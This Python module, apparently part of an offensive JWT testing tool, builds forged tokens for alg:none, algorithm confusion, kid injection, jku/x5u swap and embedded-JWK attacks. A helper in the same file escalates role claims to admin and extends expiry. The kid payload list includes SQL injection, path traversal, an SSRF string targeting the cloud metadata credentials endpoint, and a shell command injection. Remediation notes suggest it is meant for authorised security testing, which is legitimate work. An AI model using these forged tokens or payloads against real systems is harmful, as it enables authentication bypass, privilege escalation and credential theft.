"""JWT header attacks: alg:none, algorithm confusion, kid injection,
jku/x5u URL swap, embedded JWK.

These are the highest-payoff attacks. Almost every real-world JWT
compromise falls into one of these classes.
"""
from __future__ import annotations

from typing import Any

from commonkit.jwt_util import (
    JWT, encode_jwt, sign_hs, sign_none, _b64url_encode,
)
from wraith.mutations import TokenVariant


# ---------------------------------------------------------------------------
# alg:none family
# ---------------------------------------------------------------------------
def _build_alg_none(jwt: JWT) -> list[TokenVariant]:
    payload = _escalate(dict(jwt.payload))
    variants = []
    for alg_value in ("none", "None", "NONE", "nONe"):
        hdr = dict(jwt.header)
        hdr["alg"] = alg_value
        variants.append(TokenVariant(
            module="jwt_header",
            name=f"alg_{alg_value}",
            description=(
                f"Set header alg to '{alg_value}' and strip signature. "
                f"Vulnerable libraries accept unsigned tokens when the header "
                f"declares no algorithm."
            ),
            token=encode_jwt(hdr, payload, signature=b""),
            severity_hint="CRITICAL",
            remediation=(
                "Explicitly reject alg='none' server-side. Whitelist "
                "algorithms; do not trust the header's alg field."
            ),
        ))
    return variants


# ---------------------------------------------------------------------------
# Algorithm confusion (RS/ES public key used as HS secret)
# ---------------------------------------------------------------------------
def _build_algorithm_confusion(
    jwt: JWT, public_key: bytes | None,
) -> list[TokenVariant]:
    if not public_key:
        return []
    payload = _escalate(dict(jwt.payload))
    variants = []
    for hs_alg in ("HS256", "HS384", "HS512"):
        hdr = dict(jwt.header)
        hdr["alg"] = hs_alg
        variants.append(TokenVariant(
            module="jwt_header",
            name=f"alg_confusion_{hs_alg}",
            description=(
                f"Change alg from asymmetric to {hs_alg} and HMAC-sign with "
                f"the server's PUBLIC verification key. Libraries that pick "
                f"the verification function from the header (rather than the "
                f"registered key type) accept it."
            ),
            token=sign_hs(hdr, payload, public_key, alg=hs_alg),
            severity_hint="CRITICAL",
            remediation=(
                "Pin the accepted algorithm per key, not per token. Never "
                "select the verifier via the token's alg header."
            ),
        ))
    return variants


# ---------------------------------------------------------------------------
# kid injection (SQL, path traversal, SSRF, command injection)
# ---------------------------------------------------------------------------
_KID_PAYLOADS = [
    ("kid_sqli_null",
     "' UNION SELECT 'AAAA' -- ",
     "SQL injection in kid parameter; if server does "
     "`SELECT key FROM keys WHERE kid='<kid>'`, this can force a known "
     "key value.", "AAAA"),
    ("kid_path_traversal_devnull",
     "../../../../../../dev/null",
     "Path traversal to /dev/null; if server reads the key from "
     "`keys/<kid>`, /dev/null returns empty content usable as HMAC secret.",
     ""),
    ("kid_path_traversal_favicon",
     "../../../../../../var/www/html/favicon.ico",
     "Path traversal to a predictable static file; use the file's bytes as "
     "the HMAC secret.", None),
    ("kid_ssrf_metadata",
     "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
     "SSRF via kid if the server treats kid as a URL fetch.", ""),
    ("kid_command_injection",
     "|id;",
     "Command injection if kid is passed to a shell.", ""),
]


def _build_kid_injection(jwt: JWT) -> list[TokenVariant]:
    variants = []
    payload = _escalate(dict(jwt.payload))
    for name, kid_val, desc, forced_secret in _KID_PAYLOADS:
        hdr = dict(jwt.header)
        hdr["alg"] = "HS256"
        hdr["kid"] = kid_val
        # If we can predict the resulting secret (empty for /dev/null, 'AAAA'
        # for the SQLi UNION), sign with it. Otherwise sign with empty.
        secret = forced_secret if forced_secret is not None else ""
        variants.append(TokenVariant(
            module="jwt_header",
            name=name,
            description=desc,
            token=sign_hs(hdr, payload, secret, alg="HS256"),
            severity_hint="HIGH",
            remediation=(
                "Validate kid against an allow-list; never use it to build a "
                "file path, URL, SQL query, or shell command."
            ),
        ))
    return variants


# ---------------------------------------------------------------------------
# jku / x5u swap to attacker-controlled JWKs
# ---------------------------------------------------------------------------
def _build_url_swap(jwt: JWT, attacker_jwks: str | None) -> list[TokenVariant]:
    if not attacker_jwks:
        return []
    variants = []
    payload = _escalate(dict(jwt.payload))
    for header_name in ("jku", "x5u"):
        hdr = dict(jwt.header)
        hdr["alg"] = "RS256"
        hdr[header_name] = attacker_jwks
        # We don't have an actual RSA key for signing; produce an empty-sig
        # variant. Real attacks would sign with a matching private key.
        # We still want to flag if the server FETCHES the URL (indicative).
        variants.append(TokenVariant(
            module="jwt_header",
            name=f"{header_name}_swap",
            description=(
                f"Set {header_name} to an attacker-controlled JWKs URL. "
                f"Vulnerable servers fetch it and treat the returned key as "
                f"trusted."
            ),
            token=encode_jwt(hdr, payload, signature=b""),
            severity_hint="CRITICAL",
            remediation=(
                f"Pin the {header_name} URL to a fixed allow-list or remove "
                f"support entirely."
            ),
        ))
    return variants


# ---------------------------------------------------------------------------
# Embedded JWK
# ---------------------------------------------------------------------------
def _build_embedded_jwk(jwt: JWT) -> list[TokenVariant]:
    payload = _escalate(dict(jwt.payload))
    hdr = dict(jwt.header)
    hdr["alg"] = "RS256"
    # Attacker-generated public key embedded inline
    hdr["jwk"] = {
        "kty": "RSA",
        "e": "AQAB",
        "n": "0vx7agoebGcQSuuPiLJXZptN9nndrQmbXEps2aiAFbWhM78LhWx4cbbfAAtVT86zwu"
             "1RK7aPFFxuhDR1L6tSoc_BJECPebWKRXjBZCiFV4n3oknjhMstn64tZ_2W-5JsGY4H"
             "c5n9yBXArwl93lqt7_RN5w6Cf0h4QyQ5v-65YGjQR0_FDW2QvzqY368QQMicAtaSqz"
             "s8KJZgnYb9c7d0zgdAZHzu6qMQvRL5hajrn1n91CbOpbISD08qNLyrdkt-bFTWhAI4"
             "vMQFh6WeZu0fM4lFd2NcRwr3XPksINHaQ-G_xBniIqbw0Ls1jF44-csFCur-kEgU8a"
             "wapJzKnqDKgw",
        "kid": "attacker-inline-key",
    }
    return [TokenVariant(
        module="jwt_header",
        name="embedded_jwk",
        description=(
            "Embed a public key directly in the JWT header as 'jwk'. "
            "Vulnerable libraries trust the embedded key for verification."
        ),
        token=encode_jwt(hdr, payload, signature=b""),
        severity_hint="CRITICAL",
        remediation=(
            "Never trust an embedded jwk. Always resolve keys from the "
            "authorization server's pinned JWKs endpoint."
        ),
    )]


# ---------------------------------------------------------------------------
# Payload escalation helper
# ---------------------------------------------------------------------------
def _escalate(payload: dict[str, Any]) -> dict[str, Any]:
    """Raise privileges in whatever role/permission claim the token uses."""
    escalated = dict(payload)
    for k in ("role", "roles", "scope", "scopes", "permissions", "groups",
              "authorities", "userType", "user_type", "isAdmin", "admin"):
        if k in escalated:
            v = escalated[k]
            if isinstance(v, bool):
                escalated[k] = True
            elif isinstance(v, str):
                escalated[k] = "admin"
            elif isinstance(v, list):
                escalated[k] = list(set([*v, "admin", "superuser", "root"]))
            elif isinstance(v, dict):
                escalated[k] = {**v, "admin": True}
    # Always inject a set of admin-flavored claims
    escalated.setdefault("role", "admin")
    escalated.setdefault("isAdmin", True)
    escalated.setdefault("admin", True)
    # Bump exp so the token isn't expired
    escalated["exp"] = 9999999999
    escalated.pop("nbf", None)
    return escalated


# ---------------------------------------------------------------------------
# Registry
# ---------------------------------------------------------------------------
def build(
    jwt: JWT,
    public_key: bytes | None = None,
    attacker_jwks: str | None = None,
) -> list[TokenVariant]:
    out: list[TokenVariant] = []
    out.extend(_build_alg_none(jwt))
    out.extend(_build_algorithm_confusion(jwt, public_key))
    out.extend(_build_kid_injection(jwt))
    out.extend(_build_url_swap(jwt, attacker_jwks))
    out.extend(_build_embedded_jwk(jwt))
    return out
